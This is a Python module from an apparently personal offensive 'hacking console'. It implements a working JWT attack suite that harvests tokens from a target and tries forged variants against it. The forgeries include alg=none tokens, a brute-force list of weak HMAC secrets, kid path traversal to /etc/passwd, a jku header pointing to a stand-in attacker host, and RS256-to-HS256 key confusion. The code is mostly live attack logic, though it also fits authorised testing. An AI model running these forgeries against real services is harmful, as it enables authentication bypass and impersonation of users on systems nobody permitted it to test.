# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/api_jwt_advanced.py — NEW FILE. Full JWT attack suite.
import urllib.parse
import json
import base64
import hmac
import hashlib
import time
import re
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "api_jwt_advanced",
    "category": "web",
    "description": "JWT advanced — alg confusion, key confusion, jku/x5u, kid injection, weak secret",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "TOKEN": "",          # explicit token (else auto-find)
    "WEAK_SECRETS": "secret,password,admin,changeme,jwt-secret,supersecret,mysecret,test,secret123",
    "TEST_KEY_CONFUSION": "yes",
}
REQUIRED = ["TARGET"]

JWT_RE = re.compile(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*")


def _b64dec(s):
    pad = s + "=" * ((4 - len(s) % 4) % 4)
    return base64.urlsafe_b64decode(pad.encode())


def _b64enc(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _parse(token):
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        return {
            "header": json.loads(_b64dec(parts[0])),
            "payload": json.loads(_b64dec(parts[1])),
            "signature": parts[2],
            "raw": token,
        }
    except Exception:
        return None


def _try_token(client, target, token):
    """Send token to target, see if accepted."""
    r = client.get(target, headers={"Authorization": f"Bearer {token}"})
    if not r.ok:
        return False
    low = (r.body or "").lower()
    if any(w in low for w in ("invalid", "expired", "unauthorized", "bad token")):
        return False
    return True


def _make_none_token(parsed):
    """alg=none attack."""
    hdr = dict(parsed["header"])
    hdr["alg"] = "none"
    header_b64 = _b64enc(json.dumps(hdr).encode())
    payload_b64 = _b64enc(json.dumps(parsed["payload"]).encode())
    return f"{header_b64}.{payload_b64}."


def _make_kid_traversal(parsed, path):
    """kid path traversal."""
    hdr = dict(parsed["header"])
    hdr["kid"] = path
    header_b64 = _b64enc(json.dumps(hdr).encode())
    payload_b64 = _b64enc(json.dumps(parsed["payload"]).encode())
    return f"{header_b64}.{payload_b64}.{parsed['signature']}"


def _make_alg_confusion(parsed, public_key_pem):
    """RS256 → HS256 confusion."""
    hdr = dict(parsed["header"])
    hdr["alg"] = "HS256"
    header_b64 = _b64enc(json.dumps(hdr).encode())
    payload_b64 = _b64enc(json.dumps(parsed["payload"]).encode())
    # sign with public key as HMAC secret
    sig = hmac.new(public_key_pem.encode(), f"{header_b64}.{payload_b64}".encode(),
                   hashlib.sha256).digest()
    sig_b64 = _b64enc(sig)
    return f"{header_b64}.{payload_b64}.{sig_b64}"


def _make_jku(parsed, jku_url):
    """jku injection."""
    hdr = dict(parsed["header"])
    hdr["jku"] = jku_url
    header_b64 = _b64enc(json.dumps(hdr).encode())
    payload_b64 = _b64enc(json.dumps(parsed["payload"]).encode())
    return f"{header_b64}.{payload_b64}.{parsed['signature']}"


def run(options, findings=None):
    target = options["TARGET"].strip()
    token_opt = options.get("TOKEN", "").strip()
    weak_secrets = [s.strip() for s in options.get("WEAK_SECRETS", "").split(",") if s.strip()]

    client = get_client(findings.workspace if findings else "default")
    module("JWT ADVANCED ATTACKS")
    info(f"Target: {target}")

    # get token
    tokens = []
    if token_opt:
        tokens.append(token_opt)
    else:
        r = client.get(target)
        if r.ok:
            for cookie in client.cookies_dict().values():
                m = JWT_RE.search(cookie)
                if m:
                    tokens.append(m.group(0))
            for k, v in r.headers.items():
                m = JWT_RE.search(v)
                if m:
                    tokens.append(m.group(0))
            for m in JWT_RE.finditer(r.body or ""):
                tokens.append(m.group(0))
        tokens = list(set(tokens))

    if not tokens:
        err("no JWT found — use TOKEN=your.jwt.token")
        return

    info(f"found {len(tokens)} token(s)")

    for token in tokens[:3]:
        parsed = _parse(token)
        if not parsed:
            warn("could not parse token")
            continue

        hdr = parsed["header"]
        pl = parsed["payload"]
        info(f"header: {json.dumps(hdr)}")
        info(f"payload keys: {', '.join(pl.keys())}")

        divider()
        info("=== Tests ===")

        # 1. none-alg
        if _try_token(client, target, _make_none_token(parsed)):
            found("ALG=NONE ACCEPTED")
            if findings:
                findings.add_vuln({
                    "type": "jwt_none_alg_accepted",
                    "url": target,
                    "detail": "none algorithm accepted — bypasses signature",
                }, severity="CRITICAL")
        else:
            info("alg=none rejected")

        # 2. weak secret
        if hdr.get("alg", "").upper().startswith("HS"):
            parts = token.split(".")
            matched = None
            for s in weak_secrets:
                sig = hmac.new(s.encode(), f"{parts[0]}.{parts[1]}".encode(),
                               hashlib.sha256).digest()
                if _b64enc(sig) == parts[2]:
                    matched = s
                    break
            if matched:
                found(f"WEAK HMAC SECRET: {matched!r}")
                if findings:
                    findings.add_vuln({
                        "type": "jwt_weak_secret",
                        "url": target,
                        "detail": f"secret={matched!r} — tokens can be forged",
                    }, severity="CRITICAL")
            else:
                info(f"weak secret check: not in list ({len(weak_secrets)} tested)")

        # 3. kid traversal
        if "kid" in hdr:
            for path in ("../../../../dev/null", "/dev/null", "../../../etc/passwd"):
                if _try_token(client, target, _make_kid_traversal(parsed, path)):
                    found(f"KID TRAVERSAL: {path}")
                    if findings:
                        findings.add_vuln({
                            "type": "jwt_kid_traversal",
                            "url": target,
                            "detail": f"kid={path} accepted",
                        }, severity="HIGH")
                    break

        # 4. jku injection check
        if "jku" in hdr or "x5u" in hdr:
            info(f"header contains jku/x5u — manual check needed")
            # test with attacker jku
            if _try_token(client, target, _make_jku(parsed, "https://evil.example/jwks.json")):
                found("JKU INJECTION ACCEPTED")
                if findings:
                    findings.add_vuln({
                        "type": "jwt_jku_injection",
                        "url": target,
                        "detail": "attacker jku accepted",
                    }, severity="CRITICAL")

        # 5. Algorithm confusion (RS256 → HS256) — needs public key
        info("alg confusion: requires public key — test manually if available")

        # 6. Check exp/nbf
        exp = pl.get("exp")
        if isinstance(exp, (int, float)):
            if exp < time.time():
                warn(f"token expired (exp={exp})")

    divider()
    success("JWT advanced checks complete")
